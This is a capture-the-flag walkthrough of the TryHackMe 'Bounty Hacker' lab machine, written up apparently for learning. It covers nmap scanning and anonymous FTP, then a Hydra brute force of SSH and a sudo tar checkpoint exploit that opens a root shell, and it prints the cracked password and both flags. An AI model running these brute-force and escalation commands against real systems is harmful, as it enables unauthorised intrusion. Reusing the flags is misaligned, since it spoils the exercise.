
https://tryhackme.com/room/cowboyhacker?utm_campaign=social_share&utm_medium=social&utm_content=room&utm_source=copy&share_date=2026-12-02&sharerId=6a0527e3d3db73312ac8fa32

# TryHackMe – Bounty Hacker

## Complete Machine Walkthrough

![](images/Screenshot%20From%202026-12-02%2007-34-10.png)

**Platform:** TryHackMe  
**Machine:** Bounty Hacker  
**Difficulty:** Easy  
**Operating System:** Ubuntu Linux  
**Target IP:** `10.49.139.145` (IP recorded during this session)

---

## 1. Introduction

Bounty Hacker is a beginner-friendly Linux machine that demonstrates several important penetration-testing techniques:

- Network enumeration using Nmap
    
- Anonymous FTP access
    
- Information gathering through exposed files
    
- Password brute-forcing using Hydra
    
- SSH authentication
    
- Linux privilege escalation using misconfigured Sudo permissions
    
- GTFOBins exploitation
    

The objective is to obtain the user flag and escalate privileges to root.

## 2. Network Enumeration – Nmap

First, I scanned the target machine to identify open ports and running services.

**Command:**

```
nmap -sC -sV -T4 10.49.139.145
```

**Results:**

![](images/Screenshot%20From%202026-12-02%2007-42-22.png)

|Port|Service|Version|
|---|---|---|
|21|FTP|vsftpd 3.0.5|
|22|SSH|OpenSSH 8.2p1|
|80|HTTP|Apache 2.4.41|

Important discovery:

The FTP service allows anonymous authentication.

```
21/tcp open ftp vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed
```

This provides an opportunity to investigate the FTP server without valid credentials.

3. **FTP Enumeration**

![](images/Screenshot%20From%202026-12-02%2008-18-43.png)

I connected to the FTP service using anonymous authentication.

![](images/Screenshot%20From%202026-12-02%2008-12-49.png)

```
ftp 10.49.139.145
```

At the login prompt:

```
Name: anonymous
```

The server accepted the login:

```
230 Login successful.
```

Initially, the directory listing returned a permission error. However, a subsequent listing using active FTP mode revealed two files:

```
locks.txt
task.txt
```

I downloaded both files.

```
get locks.txt
get task.txt
```

After downloading, I examined their contents.

**Command:**

```
cat task.txt
```

Output:

```
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-lin
```

![](images/Screenshot%20From%202026-12-02%2008-14-39.png)

The task file revealed an important username clue: `lin`.

Next, I examined the password list.

```
cat locks.txt
```

![](images/Screenshot%20From%202026-12-02%2008-14-27.png)
The file contained 26 possible passwords, many related to the terms Red Dragon and Syndicate.

This suggested that the files could be used to identify valid SSH credentials.



## 4. SSH Password Discovery – Hydra

![](images/Screenshot%20From%202026-12-02%2008-57-11.png)

Based on the information collected from FTP:

- Username: `lin`
    
- Password list: `locks.txt`
    

I used Hydra to test the password candidates against SSH.

**Command:**

```
hydra -l lin -P locks.txt 10.49.139.145 ssh
```

Explanation:

- `hydra` – Password-cracking tool.
    
- `-l lin` – Specifies a single username.
    
- `-P locks.txt` – Specifies the password wordlist.
    
- `10.49.139.145` – Target IP.
    
- `ssh` – Target service.
    

**Successful result:**

```
[22][ssh]
host: 10.49.139.145
login: lin
password: RedDr4gonSynd1cat3
```

We successfully recovered the SSH credentials.


![](images/Screenshot%20From%202026-12-02%2008-20-45.png)

## 5. Initial Access – SSH Login

Using the discovered credentials, I connected to the target machine.

```
ssh lin@10.49.139.145
```

After entering the password, I obtained a shell as the user `lin`.

The machine was running:

```
Ubuntu 20.04.6 LTS
Linux 5.15.0-139-generic x86_64
```

I checked the Desktop directory.

```
ls
```

Output:

```
user.txt
```

I retrieved the user flag.

```
cat user.txt
```

**User Flag:**

```
THM{CR1M3_SyNd1C4T3}
```

![](images/Screenshot%20From%202026-12-02%2008-21-13.png)
## 6. Privilege Escalation – Sudo Enumeration

After obtaining user access, I checked which commands the current user could execute with elevated privileges.

**Command:**

```
sudo -l
```

The output revealed:

```
User lin may run the following commands:

(root) /bin/tar
```

This was an important discovery.

The user `lin` could execute the `tar` utility as root without needing a separate root password.

The `tar` command supports checkpoint functionality, including the ability to execute a command when a checkpoint is reached.

This functionality can be abused to obtain a privileged shell.

## 7. Root Privilege Escalation – Tar

I used the following command to exploit the Sudo misconfiguration.

**Command:**

```
sudo tar -cf /dev/null /dev/null \
--checkpoint=1 \
--checkpoint-action=exec=/bin/sh
```

Explanation:

- `sudo` – Executes the command with root privileges.
    
- `tar` – Archive utility.
    
- `-cf /dev/null` – Creates an archive directed to `/dev/null`.
    
- `--checkpoint=1` – Triggers a checkpoint after one record.
    
- `--checkpoint-action=exec=/bin/sh` – Executes `/bin/sh` when the checkpoint is reached.
    

The command successfully spawned a shell with root privileges.

I verified the current user:

```
whoami
```

Output:

```
root
```

We successfully escalated from the low-privileged user `lin` to root.

## 8. Root Flag

After obtaining root access, I navigated to the root directory and read the root flag.

```
cat /root/root.txt
```

**Root Flag:**

```
THM{80UN7Y_h4cK3r}
```
![](images/Screenshot%20From%202026-12-02%2008-21-18.png)
---

## 9. Final Results

|Objective|Result|
|---|---|
|Initial enumeration|Completed|
|Anonymous FTP access|Successful|
|FTP file discovery|Successful|
|SSH password discovery|Successful|
|SSH initial access|Successful|
|User flag|Captured|
|Sudo enumeration|Completed|
|Root privilege escalation|Successful|
|Root flag|Captured|

## 10. Key Learning Outcomes

This machine helped demonstrate several practical Linux penetration-testing concepts:

1. **Nmap:** Identifying open ports and service versions.
    
2. **Anonymous FTP:** Accessing exposed files without authentication.
    
3. **Information Gathering:** Extracting usernames and password candidates from accessible files.
    
4. **Hydra:** Performing SSH password auditing with a custom wordlist.
    
5. **SSH:** Obtaining initial access using discovered credentials.
    
6. **Sudo Enumeration:** Identifying commands that can be executed with elevated privileges.
    
7. **GTFOBins:** Understanding how permitted Linux utilities can be abused for privilege escalation.
    

## 11. Conclusion

The Bounty Hacker machine demonstrates how seemingly small security weaknesses can lead to complete system compromise.

The attack began with network enumeration, followed by anonymous FTP access. The exposed files provided a username and a password list, which helped recover valid SSH credentials using Hydra.

After obtaining access as `lin`, I enumerated Sudo permissions and discovered that the user could execute `/bin/tar` as root. By abusing the checkpoint functionality of `tar`, I obtained a root shell and successfully captured both flags.

**Final Status: Machine Successfully Compromised – User and Root Flags Captured.**
